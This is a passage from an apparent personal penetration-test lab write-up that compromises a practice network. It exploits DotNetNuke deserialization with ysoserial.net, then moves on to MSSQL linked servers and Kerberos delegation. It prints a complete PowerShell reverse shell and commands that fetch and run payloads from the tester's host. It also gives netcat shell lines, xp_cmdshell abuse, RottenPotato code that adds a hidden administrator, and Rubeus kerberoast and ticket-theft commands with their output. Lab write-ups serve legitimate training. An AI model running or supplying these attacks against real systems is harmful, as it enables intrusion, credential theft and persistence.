 16      + Entry '/admin/' in robots.txt returned a non-forbidden or redirect HTTP
         code (301)
 17      + Entry '/admin/' in robots.txt returned a non-forbidden or redirect HTTP
         code (301)
 18      + Entry '/admin/' in robots.txt returned a non-forbidden or redirect HTTP
         code (301)
 19      + Entry '/admin/' in robots.txt returned a non-forbidden or redirect HTTP
         code (301)
 20      + Entry '/admin/' in robots.txt returned a non-forbidden or redirect HTTP
         code (301)
 21      + "robots.txt" contains 133 entries which should be manually viewed.
 22      + Allowed HTTP Methods: OPTIONS, TRACE, GET, HEAD, POST
 23      + Public HTTP Methods: OPTIONS, TRACE, GET, HEAD, POST
 24      + OSVDB-3092: /login/: This might be interesting...
 25      + OSVDB-3092: /register/: This might be interesting...
 26      + /Portals/_default/Cache/ReadMe.txt: DotNetNuke default page found. Look
         for an admin interface on /tabid/19/, /tabid/36/ or enumerate numbers to
         identify logins/content.
 27      + 7997 requests: 0 error(s) and 16 item(s) reported on remote host
 28      + End Time:          2020-04-12 16:47:40 (GMT1) (258 seconds)
 29      ---------------------------------------------------------------------------
 30      + 1 host(s) tested




It finds some interesting stuff, mainly:


 1    /Portals/_default/Cache/ReadMe.txt: DotNetNuke default page found. Look for
      an admin interface on /tabid/19/, /tabid/36/ or enumerate numbers to identify
      logins/content.




However, it doesn't contain anything:


 1    This directory is used for file-based cache synchronization on a web farm.
      It is also used for serialized cache objects that are persisted to disk.




 Deserialisation


This module reveals how it identifies the version. It works by requesting this host:
http://10.10.110.10/Documentation/License.txt

And then uses the following Ruby to get the version by running an if over the
years:

## Page 17

1   if year >= 2018
  2     print_warning(
  3         %q(DNN Version Found: v9.2.0+ - Requires ENCRYPTED and SESSION_TOKEN.
  4   Setting target to 3 (v9.2.0 - v9.2.1). Site may also be 9.2.2.
  5   Try setting target 4 and supply a file of of verification codes or specifiy
      valid Key and IV values.")
  6     )
  7     datastore['TARGET'] = 3
  8   elsif year == 2017
  9     print_warning('DNN Version Found: v9.0.1 - v9.1.1 - May require
      ENCRYPTED')
 10     datastore['TARGET'] = 2
 11   elsif year < 2017 && year > 2008
 12     print_good("DNN Version Found: v5.1.0 - v9.0.1")
 13     datastore['TARGET'] = 1
 14   elsif year == 2008
 15     print_warning("DNN Version is either v5.0.0 (vulnerable) or 4.9.x (not
      vulnerable).")
 16     datastore['TARGET'] = 1
 17   else
 18     print_warning("Could not determine DNN version. Target may still be
      vulnerable. Manually set the Target value")
 19   end
 20   end




Metasploit    lands on: [!] DNN Version Found: v9.0.1 - v9.1.1 - May require
ENCRYPTED    from the year 2017 , which can be seen in the file:

## Page 18

1     DotNetNuke - http://www.dotnetnuke.com
 2     Copyright (c) 2002-2017
 3     by DotNetNuke Corporation
 4
 5     Permission is hereby granted, free of charge, to any person obtaining a copy
       of this software and associated documentation files (the "Software"), to deal
       in the Software without restriction, including without limitation the rights
       to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
       copies of the Software, and to permit persons to whom the Software is
       furnished to do so, subject to the following conditions:
 6
 7     The above copyright notice and this permission notice shall be included in
       all copies or substantial portions of the Software.
 8
 9     THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
       IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
       FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
       AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
       LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
       OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
       SOFTWARE.




I messed with a lot of stuff within the module
( windows/http/dnn_cookie_deserialization_rce ), here was the output of my last
run:


  1    [*] Trying to determine DNN Version...
  2    [*] Checking version at /Documentation/License.txt ...
  3    [!] DNN Version Found: v9.0.1 - v9.1.1 - May require ENCRYPTED
  4    [*] Checking for custom error page at: /_ ...
  5    [+] Custom error page detected.
  6    [*] Powershell command length: 2297
  7    [*] Payload Object Created.
  8    [*] Started reverse TCP handler on 10.10.14.9:80
  9    [*] Sending Exploit Payload to: /_ ...
 10    [*] Exploit completed, but no session was created.




I found this: https://gist.github.com/pwntester/72f76441901c91b25ee7922df5a8a9
e4

This has some example payloads, notably:


  1    <profile>

## Page 19

2       <item key="name1:key1"
      type="System.Data.Services.Internal.ExpandedWrapper`2[[DotNetNuke.Common.Uti
      lities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider,
      PresentationFramework, Version=4.0.0.0, Culture=neutral,
      PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0,
      Culture=neutral, PublicKeyToken=b77a5c561934e089">
  3           <ExpandedWrapperOfFileSystemUtilsObjectDataProvider
      xmlns:xsd="http://www.w3.org/2001/XMLSchema"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  4                 <ExpandedElement />
  5                 <ProjectedProperty0>
  6                    <MethodName>PullFile</MethodName>
  7                    <MethodParameters>
  8                         <anyType
      xsi:type="xsd:string">http://ctf.pwntester.com/shell.aspx</anyType>
  9                         <anyType
      xsi:type="xsd:string">C:\inetpub\wwwroot\dotnetnuke\shell.aspx</anyType>
 10                    </MethodParameters>
 11                    <ObjectInstance xsi:type="FileSystemUtils"></ObjectInstance>
 12                 </ProjectedProperty0>
 13           </ExpandedWrapperOfFileSystemUtilsObjectDataProvider>
 14       </item>
 15   </profile>




This can be modified to:


  1   <profile>
  2       <item key="name1:key1"
      type="System.Data.Services.Internal.ExpandedWrapper`2[[DotNetNuke.Common.Uti
      lities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider,
      PresentationFramework, Version=4.0.0.0, Culture=neutral,
      PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0,
      Culture=neutral, PublicKeyToken=b77a5c561934e089">
  3           <ExpandedWrapperOfFileSystemUtilsObjectDataProvider
      xmlns:xsd="http://www.w3.org/2001/XMLSchema"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  4                 <ExpandedElement />
  5                 <ProjectedProperty0>
  6                    <MethodName>PullFile</MethodName>
  7                    <MethodParameters>
  8                         <anyType
      xsi:type="xsd:string">http://10.10.14.9/ASPX_Shell.aspx</anyType>
  9                         <anyType
      xsi:type="xsd:string">C:\inetpub\wwwroot\DotNEtNuke\mez0.aspx</anyType>
 10                    </MethodParameters>
 11                    <ObjectInstance xsi:type="FileSystemUtils"></ObjectInstance>
 12                 </ProjectedProperty0>
 13           </ExpandedWrapperOfFileSystemUtilsObjectDataProvider>
 14       </item>

## Page 20

15    </profile>




The path was identified by downloading the corresponding version from GitHub
and checking that the Documentation/License.txt path matched up to the location
on the server. As it is, the above should be correct.

However, it doesn't work.



Code Execution

Starting with this shell, I edited the first line:


  1    $socket = new-object System.Net.Sockets.TcpClient('127.0.0.1', 413);
  2    if($socket -eq $null){exit 1}
  3    $stream = $socket.GetStream();
  4    $writer = new-object System.IO.StreamWriter($stream);
  5    $buffer = new-object System.Byte[] 1024;
  6    $encoding = new-object System.Text.AsciiEncoding;
  7    do
  8    {
  9         $writer.Flush();
 10         $read = $null;
 11         $res = ""
 12         while($stream.DataAvailable -or $read -eq $null) {
 13             $read = $stream.Read($buffer, 0, 1024)
 14         }
 15         $out = $encoding.GetString($buffer, 0,
       $read).Replace("`r`n","").Replace("`n","");
 16         if(!$out.equals("exit")){
 17             $args = "";
 18             if($out.IndexOf(' ') -gt -1){
 19                 $args = $out.substring($out.IndexOf(' ')+1);
 20                 $out = $out.substring(0,$out.IndexOf(' '));
 21                 if($args.split(' ').length -gt 1){
 22                     $pinfo = New-Object System.Diagnostics.ProcessStartInfo
 23                     $pinfo.FileName = "cmd.exe"
 24                     $pinfo.RedirectStandardError = $true
 25                     $pinfo.RedirectStandardOutput = $true
 26                     $pinfo.UseShellExecute = $false
 27                     $pinfo.Arguments = "/c $out $args"
 28                     $p = New-Object System.Diagnostics.Process
 29                     $p.StartInfo = $pinfo
 30                     $p.Start() | Out-Null
 31                     $p.WaitForExit()
 32                     $stdout = $p.StandardOutput.ReadToEnd()
 33                     $stderr = $p.StandardError.ReadToEnd()
 34                     if ($p.ExitCode -ne 0) {

## Page 21

35                          $res = $stderr
 36                      } else {
 37                          $res = $stdout
 38                      }
 39                 }
 40                 else{
 41                      $res = (&"$out" "$args") | out-string;
 42                 }
 43             }
 44             else{
 45                 $res = (&"$out") | out-string;
 46             }
 47             if($res -ne $null){
 48             $writer.WriteLine($res)
 49         }
 50         }
 51   }While (!$out.equals("exit"))
 52   $writer.close();
 53   $socket.close();
 54   $stream.Dispose()




Next, create a base64 blob out of it, like this:



 1    cat reverse.ps1|iconv -t UTF-16LE|base64 -w0




This will produce a chunky piece of base64 , which can then be passed into
ysoserial.net :




 1    .\ysoserial.exe -p DotNetNuke -m run_command -c "powershell.exe -
      EncodedCommand
      SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
      HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
      AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA="




With that, request a 404 on the web app, and send this payload in the
DNNPersonalization      parameter.

And then:

## Page 22

1    listening on [any] 443 ...
 2    connect to [10.10.14.9] from (UNKNOWN) [10.10.110.10] 49989
 3    whoami
 4    nt authority\network service




This shell is pretty dire, can I upgrade it? Before moving onto a meterpreter , I'll
try get a nishang shell.

Nishang doesn't work, its too long when encoded:


  1    HTTP/1.1 400 Bad Request
  2    Content-Type: text/html; charset=us-ascii
  3    Server: Microsoft-HTTPAPI/2.0
  4    Date: Mon, 13 Apr 2020 10:01:16 GMT
  5    Connection: close
  6    Content-Length: 346
  7
  8    <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML
       4.01//EN""http://www.w3.org/TR/html4/strict.dtd">
  9    <HTML><HEAD><TITLE>Bad Request</TITLE>
 10    <META HTTP-EQUIV="Content-Type" Content="text/html; charset=us-ascii">
       </HEAD>
 11    <BODY><h2>Bad Request - Request Too Long</h2>
 12    <hr><p>HTTP Error 400. The size of the request headers is too long.</p>
 13    </BODY></HTML>




Next, I'll try debug why the DownloadString isn't working.



DownloadString()

Whilst in the shell, I ran this:


 1    powershell.exe -ep bypass iex (New-Object
      Net.WebClient).DownloadString('http://10.10.14.9/test')




Which actually did the request:


 1    connect to [10.10.14.9] from (UNKNOWN) [10.10.110.10] 50003
 2    GET /test HTTP/1.1
 3    Host: 10.10.14.9
 4    Connection: Keep-Alive

## Page 23

Passing this into ysoserial.net :


 1   .\ysoserial.exe -p DotNetNuke -m run_command -c "powershell.exe -ep bypass
     iex (New-Object Net.WebClient).DownloadString('http://10.10.14.9/test')"




And dropping that in the request:


 1   listening on [any] 80 ...
 2   connect to [10.10.14.9] from (UNKNOWN) [10.10.110.10] 50007
 3   GET /test HTTP/1.1
 4   Host: 10.10.14.9
 5   Connection: Keep-Alive




And trying to serve nishang :


 1   .\ysoserial.exe -p DotNetNuke -m run_command -c "powershell.exe -ep bypass
     iex (New-Object Net.WebClient).DownloadString('http://10.10.14.9/Invoke-
     PowerShellTcp.ps1')"




Well it did the request, but no shell:


 1   10.10.110.10 - - [13/Apr/2020 11:15:46] "GET /Invoke-PowerShellTcp.ps1
     HTTP/1.1" 200 -




DownloadFile()

With this, I was able to get nc64.exe on the box:



 1       .\ysoserial.exe -p DotNetNuke -m run_command -c "powershell.exe -ep bypass
     invoke-webrequest -uri http://10.10.14.9/nc64.exe -outfile C:\dotnetnuke"




c:\dotnetnuke     is where the server is hosted. So, it makes sense I can write
there.

Now, using this:

## Page 24

1    c:\dotnetnuke\nc64.exe -nv 10.10.14.9 443 -e powershell.exe




To speed this up, this works:


 1     .\ysoserial.exe -p DotNetNuke -m run_command -c "cmd /c
      c:\dotnetnuke\nc64.exe -nv 10.10.14.9 443 -e powershell.exe"




 Exploring 10.10.110.10


Now that I am on the box, I need a few things.

     Flags
     Administrator
     Persistance

Checking the c:\dotnetnuke directory reveals the first flag:


 1    Cyb3rN3t1C5{De$3R!al!z@ti0n}




A friend also recommended this: https://github.com/NetSPI/PowerUpSQL



Enumerating MSSQL

Getting it on the box:


 1    invoke-webrequest -uri http://10.10.14.9/PowerUpSQL.ps1 -outfile
      PowerUpSQL.ps1




Import it:


 1    import-module .\PowerUpSQL.ps1




Using this command, I was able to identify a linked server:

## Page 25

1    Get-SqlServerLinkCrawl -Verbose




The response looks like this:


  1   Version      : SQL Server 2016
  2   Instance     : CYWEBDW\SQLEXPRESS
  3   CustomQuery :
  4   Sysadmin     : 0
  5   Path         : {CYWEBDW\SQLEXPRESS}
  6   User         : WORKGROUP\CYWEBDW$
  7   Links        : {m3sqlw.m3c.local}
  8
  9   Version      : SQL Server 2016
 10   Instance     : M3SQLW\SQLEXPRESS
 11   CustomQuery :
 12   Sysadmin     : 1
 13   Path         : {CYWEBDW\SQLEXPRESS, m3sqlw.m3c.local}
 14   User         : sa
 15   Links        :




Enable XP_CMDSHELL

As I am sa , I am able to enable xp_cmdshell :


 1    osql -E -S "CYWEBDW" -Q "EXECUTE('sp_configure
      ''xp_cmdshell'',1;RECONFIGURE;') AT [m3sqlw.m3c.local]"




This will output the following:


 1    Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE
 2    statement to install.




This then allows me to execute commands on the linked databases. Testing this
with whoami :



 1    osql -E -S "CYWEBDW" -Q "EXECUTE('xp_cmdshell whoami') AT
      [m3sqlw.m3c.local];"

## Page 26

The output of this will be:


  1    output


  2


  3


  4
  5    ---------------------------------------------------------------------------
      ---
  6             --------------------------------------------------------------------
      ---
  7             --------------------------------------------------------------------
      ---
  8             -----------------------------------
  9    m3c\svc_sql


 10


 11


 12
 13    NULL


 14


 15


 16
 17
 18




Command Execution on m3sqlw

To get onto m3sqlw , the best way is to exploit the linked database and upload
my own beaconing.exe compiled binary.

Upload it:


 1    osql -E -S "CYWEBDW" -Q "EXECUTE('exec master..xp_cmdshell ''powershell -NoP
      -NonI -c Invoke-WebRequest -Uri http://10.10.14.9/shelly.exe -OutFile
      c:\users\public\documents\shelly.exe''') AT [m3sqlw.m3c.local]"




Then execute it for a shell:

## Page 27

1      osql -E -S "CYWEBDW" -Q "EXECUTE('exec master..xp_cmdshell ''powershell -c
        Start-Process -NoNewWindow -FilePath c:\users\public\documents\shelly.exe -
        ArgumentList ''''10.10.14.9 80''''''') AT [m3sqlw.m3c.local]"




Shell:


 1      listening on [any] 80 ...
 2      connect to [10.10.14.9] from (UNKNOWN) [10.10.110.250] 57999
 3      Windows PowerShell
 4      Copyright (C) 2016 Microsoft Corporation. All rights reserved.
 5
 6      PS C:\Windows\system32>
 7      whoami
 8      PS C:\Windows\system32> whoami
 9      m3c\svc_sql




Flag:


 1      Cyb3rN3t1C5{Sql$erv3rL!nkCr@wl}




Rooting 10.10.110.10

I lucked out and landed as SYSTEM some how. But, I know the route is
potato.exe       so i cant be bothered.

Download this: https://github.com/foxglovesec/RottenPotato

And then add then replace this function:


  1      public void TokenRelay(BlockingCollection<byte[]> hashesIn,
         BlockingCollection<byte[]> hashesOut)
  2               {
  3                   while (bContinueServer)
  4                   {
  5
  6                       byte[] out_buffer = null;
  7                       byte[] hash = hashesIn.Take();
  8                       InitializeServer(hash, out out_buffer, out bContinueServer);
  9                       hashesOut.Add(out_buffer);
 10                       if (bContinueServer)
 11                       {
 12                           hash = hashesIn.Take();

## Page 28

13                       InitializeServer(hash, out out_buffer, out
     bContinueServer);
14
15                       ImpersonateSecurityContext(ref _hServerContext);
16                       // The above is just easier
17                       IntPtr hToken = IntPtr.Zero;
18                       mygetuser();
19
20                       QuerySecurityContextToken(ref _hServerContext, out
     hToken);
21
22                       using (WindowsImpersonationContext context =
     WindowsIdentity.Impersonate(hToken))
23                       {
24                            // add a new admin user
25                            string Name = "mez0";
26                            string Pass = "Password123!";
27
28                            try
29                            {
30                                  DirectoryEntry AD = new
     DirectoryEntry("WinNT://" +
31                                                        Environment.MachineName +
     ",computer");
32                                  DirectoryEntry NewUser = AD.Children.Add(Name,
     "user");
33                                  NewUser.Invoke("SetPassword", new object[] {
     Pass });
34                                  NewUser.Invoke("Put", new object[] {
     "Description", "Suck my plums!" });
35                                  NewUser.CommitChanges();
36                                  DirectoryEntry grp;
37
38                                  grp = AD.Children.Find("Administrators",
     "group");
39                                  if (grp != null) { grp.Invoke("Add", new
     object[] { NewUser.Path.ToString() }); }
40                                  Console.WriteLine("Account Created
     Successfully");
41                                  Console.WriteLine("Press Enter to
     continue....");
42                            }
43                            catch (Exception ex)
44                            {
45                                  Console.WriteLine(ex.Message);
46                            }
47                       }
48
49                       /*
50                       if (V.have_seimpersonate)
51                       {

## Page 29

52                                  QuerySecurityContextToken(ref _hServerContext, out
         hToken);
 53                                  ImpersonateLoggedOnUser(hToken);
 54                             }
 55                             */
 56
 57                            // Console.WriteLine("BOOM!... Sleep: {0}msec",
         V.sleep_time);
 58                            // Thread.Sleep(V.sleep_time);
 59
 60                            // hashesOut.Add(new byte[] { 99 }); // if finished pass
         99
 61                        }
 62                   }
 63               }




Whilst on the host, mimikatz wasn't letting me dump creds:


 1       ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)




                          Sharphound Analysis: m3c.local

Once on the box, I ran sharphound and took a look through bloodhound . I found a
fairly obvious route:



svc_sql       has the AllowedToDelegate permission, which means:



     “
     The user SVC_SQL@M3C.LOCAL has the constrained delegation privilege
     to the computer M3WEBAW.M3C.LOCAL. The constrained delegation
     primitive allows a principal to authenticate as any user to specific services
     (found in the msds-AllowedToDelegateTo LDAP property in the source node
     tab) on the target computer. That is, a node with this privilege can
     impersonate any domain principal (including Domain Admins) to the specific
     service on the target host. One caveat- impersonated users can not be in the
     "Protected Users" security group or otherwise have delegation privileges
     revoked. An issue exists in the constrained delegation where the service
     name (sname) of the resulting ticket is not a part of the protected ticket
     information, meaning that an attacker can modify the target service name to
     any service of their choice. For example, if msds-AllowedToDelegateTo is
     “HTTP/host.domain.com”, tickets can be modified for LDAP/HOST/etc.

## Page 30

service names, resulting in complete server compromise, regardless of the
  specific service listed.




So, the next step is Constrained Delegation .



 Constrained Delegation


From Harmj0y :



  “
  In essence, constrained delegation is a way to limit exactly what services a
  particular machine/account can access while impersonating other users.

  The ‘service’ specified is a service principal name that the account is
  allowed to access while impersonating other users. This is
  HOST/PRIMARY.testlab.local in our above example.




This is a huge topic and that post looks over S4U2Self, S4U2Proxy, and Protocol
Transition .


The following is from the abuse info of Bloodhound :



  “
  Abusing this privilege can utilize Benjamin Delpy’s Kekeo project, proxying in
  traffic generated from the Impacket library, or using the Rubeus project's s4u
  abuse. In the following example, victim is the attacker-controlled account
  (i.e. the hash is known) that is configured for constrained delegation. That is,
   victim has the "HTTP/PRIMARY.testlab.local" service principal name (SPN)
  set in its msds-AllowedToDelegateTo property. The command first requests a
  TGT for the victim user and executes the S4U2self/S4U2proxy process to
  impersonate the "admin" user to the "HTTP/PRIMARY.testlab.local" SPN.
  The alternative sname "cifs" is substituted in to the final service ticket and
  the ticket is submitted to the current logon session. This grants the attacker
  the ability to access the file system of PRIMARY.testlab.local as the "admin"
  user.

## Page 31

1     Rubeus.exe s4u /user:victim /rc4:2b576acbe6bcfda7294d6bd18041b8fe
            /impersonateuser:admin /msdsspn:"HTTP/PRIMARY.testlab.local"
            /altservice:cifs /ptt




In the above, the /rc4:2b576acbe6bcfda7294d6bd18041b8fe flag is given. As I don't
have the svc_sql hash, I need to grab the ticket instead. As I am already this
user, it should be easy with this command:


 1        .\Rubeus.exe kerberoast tgtdeleg /target:svc_sql




Before that, upload rubeus :


 1        powershell.exe -c invoke-webrequest -uri http://10.10.14.9:443/Rubeus.exe -
          Outfile C:\Users\svc_sql\Documents\Rubeus.exe




And PowerView :



 1        powershell.exe -c invoke-webrequest -uri http://10.10.14.9:443/PowerView.ps1
          -Outfile C:\Users\svc_sql\Documents\PowerView.ps1




Confirming the service

Before playing with Rubeus , I need to find what service svc_sql is allowed to
delegate to, this can be done with:


 1        Get-NetUser -TrustedToAuth




Which outputs the following:


  1       logoncount                     : 112
  2       badpasswordtime                : 3/26/2020 6:05:01 AM
  3       department                     : Service Accounts
  4       objectclass                    : {top, person, organizationalPerson, user}
  5       displayname                    : svc_sql

## Page 32

6   lastlogontimestamp              : 4/16/2020 10:30:02 PM
  7   userprincipalname               : svc_sql@m3c.local
  8   name                            : svc_sql
  9   objectsid                       : S-1-5-21-340507432-2615605230-720798708-1292
 10   samaccountname                  : svc_sql
 11   codepage                        : 0
 12   samaccounttype                  : USER_OBJECT
 13   accountexpires                  : NEVER
 14   countrycode                     : 0
 15   whenchanged                     : 4/17/2020 2:30:02 AM
 16   instancetype                    : 4
 17   usncreated                      : 14270
 18   objectguid                      : 12abb3f4-7318-4476-b699-00205fac813a
 19   lastlogoff                      : 12/31/1600 7:00:00 PM
 20   msds-allowedtodelegateto        : {time/m3webaw.m3c.local, time/M3WEBAW}
 21   objectcategory                  :
      CN=Person,CN=Schema,CN=Configuration,DC=m3c,DC=local
 22   distinguishedname               : CN=svc_sql\ ,OU=Service
      Accounts,OU=IT,OU=Users,OU=m3c,DC=m3c,DC=local
 23   dscorepropagationdata           : 1/1/1601 12:00:00 AM
 24   serviceprincipalname            : mssqlsvc/db.m3c.local
 25   givenname                       : svc_sql
 26   memberof                        : CN=Service Accounts,OU=Security
      Groups,OU=m3c,DC=m3c,DC=local
 27   lastlogon                       : 4/17/2020 7:29:54 AM
 28   badpwdcount                     : 0
 29   cn                              : svc_sql
 30   useraccountcontrol              : NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD,
      TRUSTED_TO_AUTH_FOR_DELEGATION
 31   whencreated                     : 1/2/2020 3:39:59 PM
 32   primarygroupid                  : 513
 33   pwdlastset                      : 1/2/2020 10:39:59 AM
 34   msds-supportedencryptiontypes : 24
 35   usnchanged                      : 192582




The key piece here is:


 1    msds-allowedtodelegateto        : {time/m3webaw.m3c.local, time/M3WEBAW}




time/m3webaw.m3c.local     will be used during the ptt attack.

With that uploaded, checking if it works:

## Page 33

1   PS C:\users\svc_sql> .\Rubeus.exe
 2      ______          _
 3     (_____ \        | |
 4      _____) )_     _| |__   _____ _   _   ___
 5     |   __   /| | | |    _ \| ___ | | | |/___)
 6     | |    \ \| |_| | |_) ) ____| |_| |___ |
 7     |_|      |_|____/|____/|_____)____/(___/
 8     v1.4.2




Getting the Kerberoast hash

Cool! As I don't have the hash for svc_sql , I can grab that with kerberoast :


 1   .\Rubeus.exe kerberoast /target:svc_sql




This gives:


 1   $krb5tgs$18$*svc_apache$m3c.local$http/mq.m3c.local*$56F749C3AF30E4A917817076
     2CDA0AED$B910B24C3667CFA266FCC16A801CCADBBC08FB9A9B850BD14C697A7A0E145E8C0106
     1EC6FE57DF1B81FFB528F3E00C4C59A3B00F504733F6B365F7AB341E0DF87CA6DF28F4D1ABAA7
     4B36B8EBB9C08C0F739458C5D1C654EFFE5738A15B401E908DD85AC4E81DD1E4A1EB1CFF5A7A2
     1F7CE84CAAB849B9D8FD63445E0CA743577103A8C6B5767EC27E763F2F285F2D4EA174B2CF580
     8B74C86A097D10F35A556AA5CB99236E29B6D4709929B86D4827D22E59277544793C599F9BFB7
     2CE46B47B4E540198E54484B8F24B62A4E02D65121ADF6F5823C06BAC12F0FAAFBF0D38A5B783
     4EF84467DDAD1EECC3B116C60446A4A36DC7FC6D51CB57F121996E3E5AA21552FCE09B5B88101
     B3A5D16C80022E54ACBFFC90896CCB307B8BBAF918507F9EF44108C4C259A1B331C108590A288
     E50AD4269F3936892D6D53A4E4D0EC2657DF6E37C94BAD4EC4C366813BAC2A47602AC4D2EB301
     3946AA728C8CF2B02C1C70DAE16C1776ECE109C339965A734A1447636F081300EA449B72778E9
     619F7D2FFAE18E5B9D77AF0978B089DED28D53D04EA86DA12C6E7E68B08FC30363410F4FC2DD1
     F4F000919FAE47F6931B91F28A440EA529068D4BBEDDAFF6ECFA3A4F17801F376D3A7C55160A4
     39C4D44D9C1D192DD8D9E2A341244C4B1AC2DFDF272CBDFE93CB02AE78BFC93AEBB7E7D85B46C
     5156B59892160B58BC9C77725A37BAC418C48E60529A4F20D630EB9F650AA4CC5451AB784C0D2
     3B4D717CCB7482EFCFC6648B3D6ED0B06188855AA888155FDB02EDA8D3F90F210C7330398BFC8
     F042491F79EDA1698DEC0F228467D44BFB17AD8B58A36110F81434922712B9E1512359D6623F0
     3C64036C44D46222B8AE8F56F1AB080D2810261FBD8E9D4AD0A461A7D821A59C02C4D7F6A11FB
     1E085128A3565DD7DF43E75CCD93F3D792B366173721589B5BA108ECBF25C809096A382F2693F
     3AE89A8CB8CA7F6D7DAA0E5C2164B0DEE73347160118D36B816F20E12A58AE96D0A0A8BEF296D
     247217622C495536549FC894138E9549425C4C55758A3E21B05EB04175EE31A954D4C909C7163
     73946A29FCEF93EDD1D4F2B711909B1038E5D46D0FE08F8673E23D60D10CD8F62D336083E5020
     86DB8B409612B65F0A3625E6743DFA2F8E1FCB5A4D1F59F9E6CD8302A8CD2491AA062964D51EE
     8462ABADA8B2BB840EE26FD0AA813E8BD36387814902C66933DAED0D40DC99842D6758D18EF2E
     90023FB3843F1B92A02D5E47F2BB9BABA14A300457F478BEEE57F18FCA1A27954819518BB63D5
     3A77A081AABBE4466D02B203D5DD2C3C05B96237F7F519DA284192279E940080BDADF2A195008
     C2EE6871398CCDAEB8D410F570122E9C590D342A0155F1D3DECFA9FF2509E1E53F84D6AA064E2
     CB1FF9268D53286707698CFCE413EA8BBCEC3D2815F0B79EF9E2F332F95F516505676

## Page 34

Getting the Base64 ticket

This will be subject to cracking, but not yet. Next, grabbing a ticket. This is easily
done with:


 1   .\Rubeus.exe tgtdeleg




A chunky piece of base64 is produced:


 1   doIE9jCCBPKgAwIBBaEDAgEWooIEBTCCBAFhggP9MIID+aADAgEFoQsbCU0zQy5MT0NBTKIeMBygA
     wIBAqEVMBMbBmtyYnRndBsJTTNDLkxPQ0FMo4IDwzCCA7+gAwIBEqEDAgECooIDsQSCA60gq87ly3
     u9OT8wPHl6/3MAwhPmmLV3jv9ahROtOSiE/ah5c8jp/MBqkBfOUnmTZNDrTeT90RejTIhXE57yPod
     wcqDxjfU+clLwg9FaNneq5FUnUUuQ6B46G0KUr9iSoObRMOJYYi1pNeVHIc9W8O2OKn9C/GLaBMYs
     0+QyMG+J4gkS2kFIkIwV921xODSHAawh3r8VN8Oyq7hIE6T8q+0W7jRCPhBgkdf1hDkxw3mt9bUAP
     rD3U0EaWGsTEV4Cupq0eMqF048Pz5wb+6PlItMhQFbp/WFe8/eRqSkXgBVErwQsrQ9Bxx1JeO+RR9
     Sl56dox2NwgANATizVYBVxSs0GlKlVydMO0LuoezyFK4MEu+2/xm4wgrCuDkthh1a8RVGkv1K3hbc
     Cj9sauLYmL5IdxzE5HeEg4NVsCC1D8jiO869LCgl9jGW8QQCsLIyTXQ6Yb4bvARijOxMhxuOBNy84
     C8vJYnHQOGTfQxG0lX6p3ZV4D3nk11j+tUWmdjHEe0klgwsp8n7oZ9LBYo7Y69xkfeyGk5KSwZ7ly
     VQ0j0PzbTJmxzEyN6YREKjni502IU05cEmPYwZaRbanC80F7Eb3LDpB/DHoRN6CXa31eYF3Gy8kfY
     Z1oMkcYgz/GF46wCJF9ouXYlWkkC66PQWCl65bAmYvoxOzNOInUZaWy6ZuA1mbyMJZqLe74K8Nfjv
     ogKaoYEzazMnypwm4SN0/e/zE3Cu8PCGcGkS1Itp67WWyv74+5yA89JTpgCGVzaK7sR65+okGxZ2C
     SuMvyDG5s/xgIHQr0AVkxxuJX9ArOy56RbilxYmvhGnf1Xn4d16W6BnwxRUnxAd+UVshknbBLJ9aY
     /i1pOkfHB+612kDcEqjcLjbVvhsAgcF8pd8AFcUg6HY8g67vBs9/hRgyVjrM8F4DWE84HlX7mZ/ya
     5mIUVcCpDos3R71Mu4PHHz/wZtt8ZIHkFc1oEOr67itQke05zikOPjPTPlPTHvmZbmRXKDWzFpNQe
     YB2CYWWBwN0ujulrKp/lAxPZWbpgkEQzqgnnkhleaNvpPPW7XxNfb7HqUGLtbVX/MrGSoE7k/Zl1x
     cx64TgS/+LZZgoGrrwrbcCfd2dTNnWjA83JbCq8CUjwExlrWdUl3BRIA2d6AoEtHE95Uuc3FWmcQJ
     tIsJ0A5QtqZxE9NskCR0y0WsV1huHxvMod15qHm2yWZSdMl7C+513gAy3S9Eo4P0/ooTAIAvrmf4c
     J6A7J+Lwl9j3MpcaOB3DCB2aADAgEAooHRBIHOfYHLMIHIoIHFMIHCMIG/oCswKaADAgESoSIEIJU
     w2M3O9tbtg8h1Uftywuw1raEzlwnzh5g5bFM8BQ01oQsbCU0zQy5MT0NBTKIUMBKgAwIBAaELMAkb
     B3N2Y19zcWyjBwMFAGChAAClERgPMjAyMDA0MTcxMTExMzhaphEYDzIwMjAwNDE3MjEwMDAwWqcRG
     A8yMDIwMDQyNDExMDAwMFqoCxsJTTNDLkxPQ0FMqR4wHKADAgECoRUwExsGa3JidGd0GwlNM0MuTE
     9DQUw=




Exploiting Constrained Delegation

Attempt 1

With that, I can now /ptt . There are some important flags here:

     /ticket : This is the base64 Kerberos Ticket

     /impersonateuser : The user to impersonate

     /domain : The domain to authenticate to

## Page 35

msdsspn : The service to delegate to

      /dc : The domain controller

      /ptt : A pass-the-ticket attack



All together, it looks like this:


 1    .\Rubeus.exe s4u
